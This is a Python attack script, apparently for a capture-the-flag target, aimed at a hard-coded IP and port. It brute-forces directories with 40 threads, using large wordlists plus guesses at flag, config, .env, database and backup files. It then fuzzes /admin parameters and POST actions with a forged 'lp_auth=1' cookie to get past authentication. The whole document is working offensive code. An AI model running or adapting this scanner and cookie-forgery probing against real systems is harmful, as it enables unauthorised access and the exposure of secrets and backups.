# -*- coding: utf-8 -*-
"""t86: 并发目录爆破(找配置/flag 文件) + lp_auth=1 下 /admin 参数级深挖"""
import os, sys, time, hashlib, re
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests

BASE = "http://110.42.47.164:32092"
DICT_DIR = r"C:\Users\ASUS\.config\TscanPlus\config\DirDict"
WORDS = []

def load(fn, limit=None):
    p = os.path.join(DICT_DIR, fn)
    if not os.path.exists(p):
        return []
    out = []
    with open(p, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            w = line.strip()
            if not w or w.startswith("#"):
                continue
            out.append(w)
            if limit and len(out) >= limit:
                break
    return out

for fn, lim in [("dir-9.6k.txt", None), ("php-3.2k.txt", None), ("Backup-5.7k.txt", None)]:
    ws = load(fn, lim)
    print("loaded %s -> %d" % (fn, len(ws)))
    WORDS.extend(ws)

EXTRA = ["flag", "flag.txt", "flag.php", "flag.json", "config", "config.php", "config.json",
         "config.ini", "config.yaml", "config.yml", "config.conf", "settings.php", "options.php",
         "app.php", "app.json", "app.ini", "database.php", "db.php", "db.json", "env", ".env",
         "admin.php", "admin.json", "secret", "secret.txt", "secret.php", "key.php", "key.txt",
         "lp-config.php", "litepress.php", "litepress.json", "backup.zip", "app.zip", "src.zip",
         "www.zip", "html.zip", "app.db", "app.sqlite", "database.sqlite", "data.db", "main.db"]
WORDS.extend(EXTRA)

seen = set()
paths = []
for w in WORDS:
    w = w.strip().lstrip("/")
    if not w or w in seen:
        continue
    seen.add(w)
    paths.append("/" + w)
print("total unique paths: %d" % len(paths))

S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Connection": "close"})

BASE_MD5 = None
BASE_LEN = None

def probe(p, cookie=None):
    for attempt in range(2):
        try:
            h = {}
            if cookie:
                h["Cookie"] = cookie
            r = S.get(BASE + p, headers=h, timeout=12, allow_redirects=False)
            return p, r.status_code, len(r.content), hashlib.md5(r.content).hexdigest(), r.headers.get("Content-Type", "")
        except Exception:
            if attempt == 1:
                return p, -1, 0, "", ""

hits = []
t0 = time.time()
with ThreadPoolExecutor(max_workers=40) as ex:
    futs = {ex.submit(probe, p): p for p in paths}
    done = 0
    for fu in as_completed(futs):
        done += 1
        p, st, ln, md5, ct = fu.result()
        if done % 2000 == 0:
            print("  ...%d/%d  %.0fs  hits=%d" % (done, len(paths), time.time()-t0, len(hits)))
        if st in (-1,):
            continue
        if st != 404:
            hits.append((p, st, ln, md5, ct))

print("\n=== 非 404 结果 (%d) ===" % len(hits))
for p, st, ln, md5, ct in sorted(hits, key=lambda x: (x[1], x[2])):
    print("  %-3d %-8d %-34s %-28s %s" % (st, ln, md5[:8], ct[:26], p))
print("elapsed %.1fs" % (time.time()-t0))

# ---------- B. /admin 参数级深挖（带 lp_auth=1）----------
print("\n=== B. /admin 带 lp_auth=1 的参数深挖 ===")
BASE_ADMIN = probe("/admin", cookie="lp_auth=1")
print("  baseline /admin lp_auth=1 -> %s len=%d" % (BASE_ADMIN[1], BASE_ADMIN[2]))
bl = BASE_ADMIN[2]
bm = BASE_ADMIN[3]
names = ["view", "page", "section", "tab", "do", "op", "show", "panel", "module", "sub",
         "action", "act", "cmd", "run", "exec", "options", "config", "flag", "settings",
         "mode", "type", "part", "area", "block", "what", "target", "load", "include",
         "file", "path", "name", "id", "p", "s", "q", "k", "key", "token", "secret",
         "lp_options", "lp_config", "admin", "dashboard", "manage", "system", "site"]
vals = ["options", "config", "flag", "settings", "1", "true", "admin", "all", "list", "show"]
for n in names:
    for v in vals:
        p = "/admin?%s=%s" % (n, v)
        r = probe(p, cookie="lp_auth=1")
        if r[2] != bl or r[3] != bm:
            print("  *** DIFF %-42s st=%s len=%d md5=%s" % (p, r[1], r[2], r[3][:8]))

# ---------- C. POST /admin 表单深挖 ----------
print("\n=== C. POST /admin 带 lp_auth=1 ===")
for data in [{"action": "options"}, {"do": "options"}, {"op": "options"},
             {"action": "batch"}, {"requests": "[]"}, {"cmd": "options"},
             {"view": "options"}, {"lp_action": "options"}, {"submit": "1"}]:
    try:
        r = S.post(BASE + "/admin", data=data, headers={"Cookie": "lp_auth=1"}, timeout=12, allow_redirects=False)
        print("  %-32s st=%d len=%d md5=%s" % (str(data)[:32], r.status_code, len(r.content), hashlib.md5(r.content).hexdigest()[:8]))
    except Exception as e:
        print("  %-32s FAIL %s" % (str(data)[:32], e))
